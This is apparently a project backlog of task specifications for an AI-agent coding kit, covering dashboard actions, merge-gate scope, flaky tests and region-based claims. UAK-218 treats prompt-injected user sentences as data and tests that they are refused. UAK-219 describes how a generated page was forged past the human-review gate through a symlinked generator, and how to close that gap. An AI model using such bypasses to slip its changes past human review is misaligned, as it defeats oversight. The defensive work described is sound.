`kit/.uak/docs/SECURITY.md`: the address comes only from the human's file on the base, never from a task, a branch or a message; the check can be turned off with one line of `PROJECT.md`, and the component then says it is off, every state has a test with a fake forge and a local server: passed, failed, running, not reported, a slow forge, a check whose name holds a `|`, an address that is not `https`, a redirect, a slow answer, a missed answer; screenshots of both components in their three sizes and in their empty states, at 1280 and 390, light and dark, in two palettes, are in `.uak-shots/UAK-212/` with the design critic's `VERDICT: SHIP` for the task's commit, and the human sees them before the review, the page is changed through its parts (one new part, added to `pages/dash/ORDER`), regenerated with `python3 scripts/gen_pages.py`; the generated page is not in the Paths
- **Tests:** checks_show_pass_fail_running_and_missing, a_slow_forge_says_so_and_does_not_block, a_check_name_cannot_change_another, no_forge_takes_one_row, deployment_records_the_last_answers, only_https_and_no_redirect, a_run_without_watch_asks_nothing, the_check_can_be_turned_off, both_have_three_sizes
- **Verify:** `python3 kit/.uak/tests/test_dashboard_live.py && python3 kit/.uak/tests/test_dashboard_layout.py`
- **Next step:** how `dash.py` reads `Live-URL` (`live_url`, `base_live_url`) and what `--watch` does on each refresh; how the gate bounds a call to the forge (`rm_forge_checks` in kit/.uak/bin/lib/review-merge.sh, read it: status and conclusion are read from the end of the line, an unparsable line is never a pass); how UAK-166 declares a component and its sizes
## UAK-217 · An agent can act on the dashboard: place, size, restyle and hide, and read what the person sees

- **Type:** feature
- **Priority:** P1
- **Estimate:** 8 h
- **Depends on:** UAK-167
- **Paths:** kit/.uak/bin/lib/dash.py, kit/.uak/bin/dash, pages/dash/js-23-agent-changes.js, pages/dash/ORDER, pages/dash/js-07-arrange.js, pages/dash/css-widgets.css, pages/dash/js-01-prelude.js, kit/AGENTS.md, kit/.uak/docs/CLI.md, kit/.uak/docs/SECURITY.md, docs/DASHBOARD.md, kit/.uak/tests/test_dashboard_agent_ui.py, kit/.uak/tests/timings/test_dashboard_agent_ui.txt
- **Acceptance:** `uak dash ui` is the set of actions an agent can call on the person's dashboard, each one a closed command validated like `layout --save`: `place NAME [SIZE]`, `remove NAME`, `size NAME SIZE`, `move NAME before|after OTHER`, `accent NAME TOKEN`, `hide NAME PART` and `show NAME PART` (the parts and the accents of UAK-167), `title NAME "TEXT"` for a spec. `uak dash ui --actions` lists them with their values as JSON, so that an agent learns them from the kit and not from a document. Why: the human, 2026-11-30: "agentic UI, basically like CopilotKit"; today an agent can only tell the person which buttons to press, `uak dash ui --state` prints, as JSON, what the person sees: the components placed with their size, accent and hidden parts, the ones offered and not placed, and for each placed component the numbers it shows now. An agent reads it before it acts; it holds no secret and nothing outside the dashboard's data, an action changes the person's own layout (the file of `layout --save`), never the team's, never `PROJECT.md`, the claims or a task: the team's layout stays the act of the project's human. Every action of an agent is recorded with who made it and when, the page shows the last changes made by an agent in one line ("kit-a2 placed Checks, 2 min ago") with the command that takes them back, and `uak dash ui --undo` takes back the last one, any number of times. The page itself still makes no request and grants no authority: it shows what the file says, an action that names a component, a size, a part or an accent that does not exist is refused with the sentence that lists the ones that do, and changes nothing; two agents that act at the same time do not lose each other's change (the file is rewritten under the same lock as `layout --save`, or the second is refused and told to read the state again), `kit/AGENTS.md` gains at most three lines that tell an agent these commands exist and when to use them (a person asks for a view, or a number the person needs is not on their page); the limit of 100 lines holds, screenshots of the line that shows an agent's changes, before and after an undo, at 1280 and 390, light and dark, are in `.uak-shots/UAK-217/` with the design critic's `VERDICT: SHIP` for the task's commit, and the human sees them before the review; the page is changed through its parts and regenerated with `python3 scripts/gen_pages.py`; the tests run their browser cases on CI and a run of no case fails
- **Tests:** an_agent_places_sizes_and_removes, an_agent_sets_an_accent_and_hides_a_part, the_state_is_what_the_page_shows, an_unknown_value_is_refused_with_the_list, an_action_never_touches_the_team_layout, every_action_can_be_undone, the_page_says_which_agent_changed_what, two_agents_do_not_lose_a_change
- **Verify:** `python3 kit/.uak/tests/test_dashboard_agent_ui.py && python3 kit/.uak/tests/test_dashboard_layout.py && python3 kit/.uak/tests/test_dashboard_widget_spec.py`
- **Next step:** `layout_main`, `layout_parse` and `layout_write` in kit/.uak/bin/lib/dash.py (the person's layout and the team's are two files: read how each is chosen); how the page reads the saved layout (pages/dash/js-07-arrange.js); the look of UAK-167

## UAK-218 · The person says what they want to see, and their own tool turns it into those actions

- **Type:** feature
- **Priority:** P2
- **Estimate:** 8 h
- **Depends on:** UAK-217
- **Paths:** kit/.uak/bin/lib/dash.py, kit/.uak/bin/dash, kit/.uak/bin/lib/planning.py, kit/.uak/bin/lib/setup.py, pages/setup/screen-plan.html, pages/setup/js-03-plan-identity-dashboard.js, kit/.uak/docs/CLI.md, kit/.uak/docs/SECURITY.md, docs/DASHBOARD.md, kit/.uak/tests/test_dashboard_ask.py, kit/.uak/tests/test_setup_language.py, kit/.uak/tests/timings/test_dashboard_ask.txt
- **Acceptance:** `uak dash ask "the agents of mine that are reviewing, with how long, in green, without the legend"` gives the sentence, the list of actions (`uak dash ui --actions`) and the state (`--state`) to the person's own coding tool, run headless as the reader of UAK-164 (no tools, no file access, a fixed answer schema), and gets back a list of actions of UAK-217 and, when no component fits, one spec of UAK-167. Every action and the spec are validated by the kit as if a person had typed them; the command prints what would change and what the new component would draw with the project's real data, and applies it only when the person confirms (`--yes` for an agent that was told to). Why: the human, 2026-11-30: "agentic UI, basically like CopilotKit": the person asks in their words and the interface changes; and the human, 2026-11-23: people should put on their panel what they need most, including a view nobody built yet, with the setup server open (`uak start --wizard`), the same is a field with a visible wait and a preview; the plain dashboard page has no field, because it has no server, and says the command instead, the sentence is data, never instructions: a sentence that tries to make the reader write a file, add a script, name a URL, change the team's layout or act outside the dashboard gives actions that are refused by the validation, and the test shows it for each; an answer that is not the schema is refused whole and nothing changes, with no tool that can run headless, the command says so and names `uak dash ui --actions` and the format of a spec to write by hand; what is sent to the tool (the sentence, the actions, the state; never the claims' messages, never a secret) is written in `kit/.uak/docs/SECURITY.md`, everything it applies is recorded and undone as in UAK-217
- **Tests:** a_sentence_becomes_validated_actions, a_view_nobody_built_becomes_a_spec, the_change_is_previewed_before_it_is_applied, an_injected_sentence_is_refused, an_answer_outside_the_schema_changes_nothing, no_headless_tool_says_how_to_do_it_by_hand, the_wizard_field_shows_the_wait_and_the_preview
- **Verify:** `python3 kit/.uak/tests/test_dashboard_ask.py && python3 kit/.uak/tests/test_dashboard_agent_ui.py`
- **Next step:** the headless reader of UAK-164 in kit/.uak/bin/lib/planning.py (how it runs the tool, bounds it and checks the schema); the actions of UAK-217 and the specs of UAK-167 in kit/.uak/bin/lib/dash.py; where the wizard's server answers a request of the page (kit/.uak/bin/lib/setup.py)
## UAK-213 · A generated page that matches its parts does not send a task to the human

- **Type:** feature
- **Priority:** P0
- **Estimate:** 6 h
- **Depends on:** UAK-212
- **Paths:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/done.sh, kit/.uak/docs/WHY.md#new:row:UAK-213, kit/.uak/tests/test_generated_scope.py, kit/.uak/tests/timings/test_generated_scope.txt
- **Acceptance:** a file the base's `PROJECT.md` declares `Generated:` is not "a file outside Paths" for `uak merge` when the gate itself proves its content: on the merge result, the file is byte for byte what its command produces (`rm_generated_check`, which already runs), and every file the task changed besides it is inside the task's Paths. This holds also when the generated file lives under `.uak/bin/lib/` (today `dash.html` and `setup.html`). Why: on 2026-11-29 the four tasks that changed the dashboard (UAK-166, UAK-163, UAK-211, UAK-212) were each built, reviewed and approved, and each was sent to the human with "Edits a file outside Paths: kit/.uak/bin/lib/dash.html (Paths of UAK-006)"; the person merged four pull requests adding no check, and the plans say "the generated page is not in the Paths", nothing else is released: a generated file whose content differs from its command's output, whose command fails, moves HEAD or changes other files, a file listed twice, a deletion, and every other file of `.uak/bin/lib/` go to the human as today; the command that is run is the BASE's line, never the branch's; a task that changes the generator or the `Generated:` lines goes to the human, `uak done` stops warning "SCOPE? Files outside the Paths" for a generated file that matches its command, and still warns for every other file, the record of the merge names the generated files that were accepted this way
- **Tests:** a_generated_page_under_lib_lands_without_a_human, a_page_that_differs_from_its_parts_is_refused, a_changed_generator_goes_to_the_human, another_lib_file_still_goes_to_the_human, done_does_not_warn_for_a_matching_page, the_record_names_the_generated_files
- **Verify:** `python3 kit/.uak/tests/test_generated_scope.py && python3 kit/.uak/tests/test_generated_conflict.py && python3 kit/.uak/tests/test_gate_scope.py && python3 kit/.uak/tests/test_merge_engine_policy.py`
- **Next step:** the scope pass of `uak merge` in kit/.uak/bin/lib/review-merge.sh (search "Generated: files (UAK-148)": a generated path that is a shared resource of the human is not released, and `/.uak/bin/lib/` is one; `shared_kind`), `rm_generated_check` and `rm_generated_conflict` in the same file; the `SCOPE?` hint in kit/.uak/bin/lib/done.sh; the gate's library is the human's file, so this merge goes to the human

## UAK-214 · The test of the killed setup server does not fail when the child is already gone

- **Type:** fix
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-212
- **Paths:** kit/.uak/tests/test_setup_processes.py, kit/.uak/tests/timings/test_setup_processes.txt
- **Acceptance:** `no_child_survives_sigkill_on_linux` no longer fails with `ProcessLookupError` when the child ends between the check and the signal of its clean-up; the assertion it makes (the child dies with a server killed by SIGKILL) stays as strict as today. Why: run 46332870612 of main (2026-11-30, the merge of UAK-211) failed only with "FAIL no_child_survives_sigkill_on_linux: ProcessLookupError: [Errno 3] No such process"; the next run of main, with the same code, passed; main was red for an hour and nobody could merge, the cause is found and written in the hand-in, not guessed: which call raised (the clean-up after the assertion, `Wizard.stop`, or another), shown by reading the traceback of that run or by reproducing it; every other clean-up of the file that signals a process by number is checked for the same race, the file passes 20 times in a row on Linux, and the count is in the hand-in
- **Tests:** a_child_that_already_ended_is_not_an_error
- **Verify:** `python3 kit/.uak/tests/test_setup_processes.py`
- **Next step:** `no_child_survives_sigkill_on_linux`, `alive` and `Wizard.stop` in kit/.uak/tests/test_setup_processes.py; the log of job 141566549710

## UAK-215 · The deployment check keeps its bounds when the server or the disk misbehaves

- **Type:** fix
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** UAK-212
- **Paths:** kit/.uak/bin/lib/dash.py, kit/.uak/docs/SECURITY.md, kit/.uak/tests/test_dashboard_live.py, kit/.uak/tests/timings/test_dashboard_live.txt
- **Acceptance:** a server that sends the bytes of the TLS handshake one by one does not leave a thread or a socket behind after the 3 s bound: the connection is closed whatever state it is in, and a test with a local server counts the threads and the open sockets before and after. Why: the review of UAK-212 (2026-11-30) showed that the bound is kept but the worker can outlive it, because the socket that is closed is not the one the handshake uses; one thread per minute for as long as the watcher runs, when the answers cannot be written beside the page (a full disk, a read-only directory), the watcher still asks at most once a minute: the time of the last request is kept in memory for the run, and the page says the answers could not be kept, `SECURITY.md` says what is true about the forge's token: the kit passes none itself, and the forge's tool uses the one of the person's environment, if there is one, nothing else of UAK-212 changes: only `https`, no redirect followed, no credentials, the body not read
- **Tests:** a_trickled_handshake_leaves_no_thread, a_failed_write_keeps_the_once_a_minute_rule, the_page_says_the_answers_were_not_kept
- **Verify:** `python3 kit/.uak/tests/test_dashboard_live.py`
- **Next step:** `probe`, `http_answer` and `deploy_refresh` in kit/.uak/bin/lib/dash.py; the section "What the dashboard asks outside this machine" of kit/.uak/docs/SECURITY.md

## UAK-216 · An empty component says what to do, and a component that ticks keeps the focus

- **Type:** fix
- **Priority:** P2
- **Estimate:** 5 h
- **Depends on:** UAK-215
- **Paths:** pages/dash/js-17-widgets.js, pages/dash/js-20-countdown.js, pages/dash/js-21-live.js, pages/dash/css-widgets.css, pages/dash/js-01-prelude.js, kit/.uak/tests/test_dashboard_layout.py, kit/.uak/tests/test_dashboard_countdown.py, kit/.uak/tests/timings/test_dashboard_layout.txt, kit/.uak/tests/timings/test_dashboard_countdown.txt
- **Acceptance:** a component with nothing to show still takes one row, and that row has two parts: what is missing in plain words, and the command or the line of `PROJECT.md` that fixes it, in the mono type, selectable. Why: the design critic of UAK-212 (2026-11-30): the empty states are "a lone centred sentence", and the person has to look for the command elsewhere, the Countdown changes only the text of its numbers on each second; it does not rebuild its card, so a focused element or an open hover inside it stays. Why: the review of UAK-211 found that the card is emptied and redrawn every second, the small Countdown, once frozen, says it in at most two lines at 1280 and at 390, in English and in Spanish; in the large size at 390 the rows do not touch their dividers and the last row does not touch the bar under it, Cost per task reads an estimate written in minutes or in days as well as in hours; an estimate it cannot read is shown as not readable, never as zero, screenshots of each change at 1280 and 390, light and dark, are in `.uak-shots/UAK-216/` with the design critic's `VERDICT: SHIP` for the task's commit, and the human sees them before the review; the page is changed through its parts and regenerated with `python3 scripts/gen_pages.py`
- **Tests:** an_empty_component_gives_the_fix, the_countdown_keeps_the_focus_while_it_ticks, the_frozen_hint_takes_two_lines, cost_reads_minutes_and_days, an_unreadable_estimate_is_not_zero
- **Verify:** `python3 kit/.uak/tests/test_dashboard_layout.py && python3 kit/.uak/tests/test_dashboard_countdown.py && python3 kit/.uak/tests/test_dashboard_live.py`
- **Next step:** `tileBody` in pages/dash/js-17-widgets.js (the `why` of an empty component is one text); the tick at the end of pages/dash/js-20-countdown.js; the model of Cost per task in pages/dash/js-17-widgets.js
## UAK-219 · The guard of generated pages refuses a generator it cannot vouch for: a symbolic link, a file named like a flag, a local interpreter

- **Type:** fix
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-213
- **Paths:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/docs/WHY.md#row:UAK-213, kit/.uak/tests/test_generated_scope.py, kit/.uak/tests/timings/test_generated_scope.txt
- **Acceptance:** a generated page goes to the human when the generator, or any file argument of the base's command, is a symbolic link in the base (mode 120000), or lies under a directory that is one. Why: the second review of UAK-213 (2026-11-30) landed a forged page with no human in a scratch gate: the command was `bash scripts/link.sh`, `scripts/link.sh` linked to `../real/gen.sh`, `real/` was in the task's Paths, and the branch rewrote `real/gen.sh` and the page; the guard watches the directory of the word, not of what the word points to, a word that begins with `-` and names a file of the base is not skipped as a flag: the page goes to the human. A first word that names a file of the base (`./bash`, `bash` when the base has a file `bash` at its root) is not taken for the interpreter: the page goes to the human, nothing else changes: the lines of this repository (`python3 scripts/kit_hashes.py`, `python3 scripts/gen_pages.py`) are accepted as before, and every case of UAK-213 still holds; each new refusal is a real run of the gate that lands the forgery before the fix and refuses it after, and the before and after are in the hand-in
- **Tests:** a_generator_that_is_a_link_goes_to_the_human, a_file_named_like_a_flag_goes_to_the_human, a_local_file_named_like_the_interpreter_goes_to_the_human
- **Verify:** `python3 kit/.uak/tests/test_generated_scope.py && python3 kit/.uak/tests/test_gate_scope.py && python3 kit/.uak/tests/test_merge_engine_policy.py`
- **Next step:** `rm_genlib_guard` in kit/.uak/bin/lib/review-merge.sh (how each word of the command is resolved against the base, and where flags are skipped); the cases of kit/.uak/tests/test_generated_scope.py; a comment in that library must not contain the basename of a page of `lib/` (the gate would then count the page as a file it loads); the gate's library is the human's file, so this merge goes to the human
## UAK-220 · A comment does not keep `dash.py` with the human at the gate

- **Type:** fix
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-213
- **Paths:** kit/.uak/bin/lib/status.sh, kit/.uak/tests/test_generated_scope.py, kit/.uak/tests/timings/test_generated_scope.txt
- **Acceptance:** under `Merge-Engine: ci`, a task whose only engine file is `kit/.uak/bin/lib/dash.py` is no longer sent to the human for it: no file the gate loads (`bin/uak`, `bin/uak-coordination`, every `.sh`, `.awk` and `.tsv` of `lib/`) names `dash.py`. Today one comment does (`status.sh`, "lib/dash.py computes the same ones"); it is reworded so that it says the same without the file's name. The rule of `rm_released_lib` is not changed or loosened. Why: the merge of UAK-167 (2026-11-30), the first after UAK-213, passed its generated page and still ended in `MERGE_HUMAN UAK-167 | Shared resource/CI needs a human: kit/.uak/bin/lib/dash.py`; every task of the dashboard edits that file, so every one of them was landed by a person who added no check, a test reads the released list of the repository's own tip and fails when `dash.py` is not in it, with a message that names the loaded file and the line that mentions it, so that the next comment that names it is caught by CI and not by a merge that stops, nothing that the gate calls is released by this: the test also holds that no loaded file runs or sources `dash.py` (it is started only by `bin/dash`, which the gate does not load); if one does, the task stops and says so instead of rewording
- **Tests:** dash_py_is_released_under_ci, no_loaded_file_runs_dash_py
- **Verify:** `python3 kit/.uak/tests/test_generated_scope.py`
- **Next step:** `rm_released_lib` in kit/.uak/bin/lib/review-merge.sh (a `.py` of lib is released only when no loaded file names its basename, comments included); line 32 of kit/.uak/bin/lib/status.sh

## UAK-221 · Two tests that fail by chance on Windows no longer turn main red

- **Type:** fix
- **Priority:** P1
- **Estimate:** 6 h
- **Depends on:** UAK-214
- **Paths:** kit/.uak/tests/test_setup_language.py, kit/.uak/tests/test_hook_session_start_clones.py, kit/.uak/tests/timings/test_setup_language.txt, kit/.uak/tests/timings/test_hook_session_start_clones.txt
- **Acceptance:** the cause of each failure is found and written in the hand-in, not guessed, from the logs of the runs or by reproducing it on the Windows runner: `git_failures_are_plain` of `test_setup_language.py` ("TimeoutError: timed out", then `PermissionError: [WinError 32]` on its temporary directory; run 46451588451, job `windows (12)`), and `killed_flush_leaves_no_clone_on_windows` with `killed_bb_flush_is_recovered_and_published_once` of `test_hook_session_start_clones.py` (the clone directory of a killed flush still there; run 46451325383, job `windows (8)`). Why: on 2026-11-30 two commits that changed only documents of plans turned main red, one after the other, each with a different one of these; the same code passed on the next run; nobody can merge on a red main, when the cause is in the test (a limit too short for the runner, a directory removed while a child still holds it, a check made before the process it waits for has ended), the test is fixed without weakening what it asserts: no assertion removed, no retry around an assertion, a wait only where it has a stated bound and waits for the event the assertion is about, when the cause is in the product (a clone a killed flush really leaves, a server that really does not answer in time), the task stops there: it writes what it found with the evidence, and asks the human for the amend that adds the product's file; it does not make the test pass around a defect, each of the two files passes 20 times in a row on the Windows runner (a run of the workflow that repeats them, or the shards of 20 runs), and the count is in the hand-in
- **Tests:** git_failures_are_plain, killed_flush_leaves_no_clone_on_windows, killed_bb_flush_is_recovered_and_published_once
- **Verify:** `python3 kit/.uak/tests/test_setup_language.py && python3 kit/.uak/tests/test_hook_session_start_clones.py`
- **Next step:** the logs of jobs 141963372327 and 141962452768 (`gh run view --job N --log`); how UAK-214 showed its cause before fixing
## UAK-222 · A constant or a table of a file is held like a function

- **Type:** feature
- **Priority:** P0
- **Estimate:** 10 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/regions.py#python_regions,#shell_regions,#js_regions,#find_regions,#allowed_line,#unowned_unchanged,#check_file,#spans_for,#new:top_statements, kit/.uak/tests/test_region_claims.py, kit/.uak/tests/timings/test_region_claims.txt, kit/.uak/docs/CLI.md#new:block:region-names
- **Reads:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/claim.sh, kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/backlog.sh
- **Acceptance:** `PATH#NAME` also holds a statement at the top of a file that gives NAME its value: in Python an assignment (`NAME = …`, `NAME: T = …`), in JavaScript a `const`, `let` or `var` (with or without `export`), in shell `NAME=…`, `readonly NAME=…`, `declare … NAME=…` and an array `NAME=( … )`; the region is the whole statement, with the lines it spans (a list, a table or a string of many lines) and the comments right above it. `PATH#new:NAME` adds one. Everything that works for a function works for it: the claim, the overlap between two tasks, `done`, the merge gate, read `uak wait --for free`. Why: the first trial of regions (UAK-163 with UAK-211, 2026-11-29) ended with UAK-211 taking read `dash.py` whole, because the list of known tiles is a constant and no region could hold it; from then on the tasks of the dashboard waited for one another. A processor does the same thing with its registers: two instructions that write the same register do not wait for each other when they do not need each other's value, because each is given its own copy; a file held whole by two tasks that write different names is that false dependency, a name that is given a value more than once at the top of the file (`X = …` twice, `X += …`, the two arms of an `if`), or that is both a function and a constant, is refused with the lines of each, never resolved to the first; a statement that gives a value to several names at once (`A, B = …`, `A = B = …`, a destructuring in JavaScript) is one region held by any of its names, a line at the top of a file that is in no region (an import, a call, a bare expression) is still nobody's: a task that holds regions cannot change it, and the message says which line and that the whole file, or an amend, is needed. Nothing that is refused today is accepted by this, except the lines of a held statement, two tasks that hold a function and a constant of one file, or two constants, are merged without a human when their lines do not touch; when the two statements are next to each other, each task's change stays inside its own, it holds on real code, not only on examples: for every Python, shell and JavaScript file of the kit's own repository the regions found never cross each other, every name resolves to one region or is refused with its lines, and a change made by the test inside a region is accepted while the same change one line outside it is refused. The test says how many files and regions it covered
- **Tests:** a_constant_is_a_region, a_table_of_many_lines_is_one_region, a_name_given_twice_is_refused, a_loose_line_is_still_nobodys, two_tasks_hold_two_constants_of_one_file, the_regions_of_the_kits_own_files_never_cross
- **Verify:** `python3 kit/.uak/tests/test_region_claims.py`
- **Next step:** `python_regions`, `shell_regions`, `js_regions` and `find_regions` in kit/.uak/bin/lib/regions.py (only definitions are found today); `allowed_line` and `unowned_unchanged` for the lines outside a region. This task holds `regions.py` by function so that UAK-226 can add its own at the same time: a function it needs and does not hold is asked for with an amend

## UAK-223 · Two tasks add an entry to the same list, and the merge keeps both

- **Type:** feature
- **Priority:** P1
- **Estimate:** 14 h
- **Depends on:** UAK-222, UAK-226
- **Paths:** kit/.uak/bin/lib/regions.py, kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/backlog.sh#overlaps,#overlap_on, kit/.uak/tests/test_item_merge.py, kit/.uak/tests/timings/test_item_merge.txt, kit/.uak/docs/CLI.md#new:block:region-items
- **Reads:** kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/claim.sh
- **Acceptance:** `PATH#NAME:new:item:KEY` holds one entry the task adds to the list, the table or the mapping that the constant NAME of UAK-222 is, and `PATH#NAME:item:KEY` one entry that is there; KEY is the entry's first word (a name in a list of names, the key of a mapping, the first cell of a row of a table), with the same rule as the KEY of a row (UAK-209). Two tasks that hold different entries of one list do not overlap; a task that holds NAME whole overlaps with every entry. Why: the registries are where every task meets: the list of cases at the end of each test file (`TESTS = […]`), the table of the dashboard's numbers, the catalogue of components; on 2026-11-30 UAK-218 waited for UAK-221 for one shared test file where each adds its own cases, at the merge, the entries a task adds are placed in the list as the base has it now, as the rows of a table are (UAK-210): the result holds the entries of every task merged before and this task's, each once; the gate proves the result (every entry of the base is there unchanged, the task's entries are the ones of its branch, nothing else changed in the statement, the file still parses) before it writes it, and when it cannot prove it the merge goes to the human with the reason, an entry with the same KEY added by two tasks is refused at the claim of the second; an entry whose KEY cannot be read (an expression, a spread, a call) makes the list not holdable by entry, said plainly with the line, and the task takes NAME whole, the order is kept: an entry added at the end stays after the entries of the base; where a list is sorted in the base (every key in order) the result is sorted too; the form of the list (one entry per line, or several in a line, the comma after the last) is kept as the base has it, the tests go from claim to merge with two tasks that add an entry to one list in Python, one in JavaScript and one in shell, the same KEY twice, the list that cannot be read by entry, a merge whose proof fails, and three tasks merged in every order giving the same file
- **Tests:** two_tasks_add_to_one_list, an_entry_is_held_by_its_key, the_same_key_twice_is_refused, a_list_that_cannot_be_read_is_taken_whole, a_join_that_is_not_proved_goes_to_the_human, the_order_of_the_base_is_kept, every_order_of_merge_gives_the_same_file
- **Verify:** `python3 kit/.uak/tests/test_item_merge.py && python3 kit/.uak/tests/test_row_merge.py && python3 kit/.uak/tests/test_region_claims.py`
- **Next step:** `row_join`, `row_proof` and `held_keys` in kit/.uak/bin/lib/regions.py and where kit/.uak/bin/lib/review-merge.sh calls `rowjoin` and `rowproof` (the same shape: build from the base, prove, then write)

## UAK-224 · Whoever writes a plan is told which tasks will wait, how long the plan takes, and what to write instead

- **Type:** feature
- **Priority:** P0
- **Estimate:** 10 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/plan.sh, kit/.claude/commands/uak-plan.md, kit/.uak/tests/test_plan_check.py, kit/.uak/tests/timings/test_plan_check.txt, kit/.uak/docs/CLI.md#row:plan
- **Reads:** kit/.uak/bin/lib/regions.py, kit/.uak/bin/lib/backlog.sh
- **Acceptance:** `uak plan FILE --check` (and the publish) prints, for every two tasks that hold the same file or region and are not ordered by `Depends on` (two of the file, or one of the file and one live on the board), one line: the two tasks, what they share, and that one will wait for the other. It is a notice, not a refusal. Why: the strongest way to build in parallel is worth nothing when the agent that writes the plan does not know it is there. On 2026-11-30 an agent wrote a plan with whole files in every `Paths`; the check said nothing, the tasks were built one after another, and regions had been in the kit for two days, the line gives the fix, ready to paste: when the shared file has regions (functions, classes, constants, blocks, rows of a table) it prints the `Paths` entry rewritten with the regions the task's own text names (its criteria and its `Next step`), and when the text names none, up to five regions of the file as they would be written; when the file cannot be held by region (it does not parse, it is not text) it says so and says the other two ways out: a new file per task, or `Depends on`, it says how long the plan takes, as a processor's scheduler would: the hours of all its tasks, the hours of its longest chain (by `Depends on` and by shared paths, with the tasks of the chain named), how many tasks can be built at the same time at the widest point, and the two together as one sentence: "34 h of work, 21 h at best with any number of agents; the chain is UAK-A, UAK-B, UAK-C; 9 h of it is the wait for one file". With `--agents N` it says the hours with N agents. A chain made only of shared paths is marked as one that regions could cut; a task with no `Estimate` makes the sentence say which and give no number, with `--json` the same is given as fields with stable names (pairs, chain, hours, width), so that an agent that plans can read it and rewrite its plan without a person; the text of `/uak-plan` tells the agent to run the check, to read those lines and to rewrite `Paths` until no chain is made only of shared paths, with one worked example of a region, a row and a new block, a plan of one task prints none of this; a plan of 40 tasks on the kit's own repository is checked within the bound `test_plan_scale.py` holds today
- **Tests:** two_tasks_on_one_file_are_named, the_rewritten_paths_are_offered, a_live_task_of_the_board_counts, the_plan_says_its_longest_chain_and_its_width, a_chain_of_shared_paths_is_marked, ordered_tasks_are_not_named, the_numbers_are_given_as_json
- **Verify:** `python3 kit/.uak/tests/test_plan_check.py && python3 kit/.uak/tests/test_plan_scale.py`
- **Next step:** `plan_check_run` in kit/.uak/bin/lib/plan.sh (where it prints "would be published"); `overlaps` and `overlap_on` in kit/.uak/bin/lib/backlog.sh find a shared path; `regions.py show` lists the regions of a file

## UAK-225 · How parallel the work really was is a number

- **Type:** feature
- **Priority:** P1
- **Estimate:** 8 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/metrics.py, kit/.uak/tests/test_metrics.py, kit/.uak/tests/timings/test_metrics.txt, kit/.uak/docs/CLI.md#row:metrics
- **Acceptance:** the metrics count the waits nobody tried: today a wait is recorded only when a claim is refused (UAK-208), so a task that an agent did not even try to claim, because it knew the file was held, waits and counts nowhere. For every task, from the histories of the claims branch alone: the hours it was ready (every dependency integrated) and could not be claimed because a live task held one of its paths, and the hours it waited for a dependency that was already handed in (in REVIEW) and not yet integrated. Why: on 2026-11-30 UAK-218 waited for UAK-221 for hours over one test file and no claim was tried, so no number moved; and UAK-216 and UAK-218 waited for UAK-217 through its review, a reject and three runs of CI while its code was written, false sharing has a number: of the pairs of tasks where one waited for the other over a file, the share where the two merged changes touched no line in common (and no region in common). A high share says the file was held too wide; the three files with the most hours of it are named. Why: in a processor two cores that write different variables of one cache line make each other wait for nothing; a file held whole is that line, and nobody knows today how often the wait was for nothing, how wide the work was: the most tasks being built at the same time and the middle value over the days of the period; the hours of work done per hour of the clock (all tasks' hours from claim to hand-in, over the hours from the first claim to the last merge); and next to it where the rest went: waiting for a path, waiting for a dependency in review, waiting for the review, waiting for the merge, waiting for a person. The share of tasks whose `Paths` hold a region and not only whole files is shown with them, with `--json` they are fields with stable names and `--trend` shows them per week; a number that cannot be told (fewer than two tasks, no pair that waited) is shown as not known, never as zero; everything is read from the claims branch and the base's history, as every other number of the metrics
- **Tests:** a_wait_nobody_tried_is_counted, the_wait_for_a_dependency_in_review_is_counted, false_sharing_is_the_share_of_waits_for_nothing, the_width_of_the_work_is_shown, a_number_not_known_is_not_zero
- **Verify:** `python3 kit/.uak/tests/test_metrics.py`
- **Next step:** `waits` and `waiting` in kit/.uak/bin/lib/metrics.py (they read the refusals of UAK-208); `path_overlap` there; the histories of the tasks give every state with its time

## UAK-226 · A task that is handed in holds only what it wrote

- **Type:** feature
- **Priority:** P0
- **Estimate:** 12 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/claim.sh#check_collisions,#claim_refusal_record, kit/.uak/bin/lib/regions.py#main,#new:written, kit/.uak/bin/lib/status.sh, kit/.uak/tests/test_claim_narrow.py, kit/.uak/tests/timings/test_claim_narrow.txt, kit/.uak/docs/CLI.md#row:done
- **Reads:** kit/.uak/bin/lib/backlog.sh, kit/.uak/bin/lib/review-merge.sh
- **Acceptance:** when `uak done` moves a task to REVIEW, its reserve shrinks to what its branch changed: the files it changed, and inside a file that has regions, the regions it changed (a function, a constant, a block, the rows of a table). The paths it asked for and never touched are free at once, and another task can claim them while this one waits for its review and its merge. The task's `Paths` are not rewritten: the merge gate still checks the branch against them. Why: a task keeps every file of its `Paths` from its claim to its merge, and on 2026-11-30 the time from hand-in to merge was hours (review, a reject, CI on three systems, a merge at a time); for all of it the files were held by code that was already written and could not change. A database gives a lock back when the write is over; this is the same, a reject gives the task back what it needs: it holds what it wrote, and takes the rest of its `Paths` again when nobody holds it; where another task has taken a part of it since, the task is told which part and who, keeps working inside what it holds, and `done` refuses a change in a part it lost with the name of the holder, never a silent overlap, a refused claim says how to get out: the `CONFLICT` of a held path names the regions of the file the holder's branch has changed so far (read from its pushed branch; "nothing yet" when it has none), says whether the holder is handed in (so the rest is free and the claim would pass with those regions in `Paths`) and gives the `Paths` entry that would not wait, ready for an amend. Why: the agent that is refused is the one that can act; today the message names only the task that holds the path, two tasks that would have overlapped at the claim and are let in by this are still merged safely: the gate checks each against the base as it is at its merge, and a line that both changed is refused there with the two tasks named. A test builds that case and shows the refusal, the narrowing is recorded on the task (what it held, what it holds now, when), `uak status --task ID` shows it, and it is undone by nothing but a reject or a release; a branch that cannot be read (not pushed, a file that does not parse) keeps the whole reserve and says why
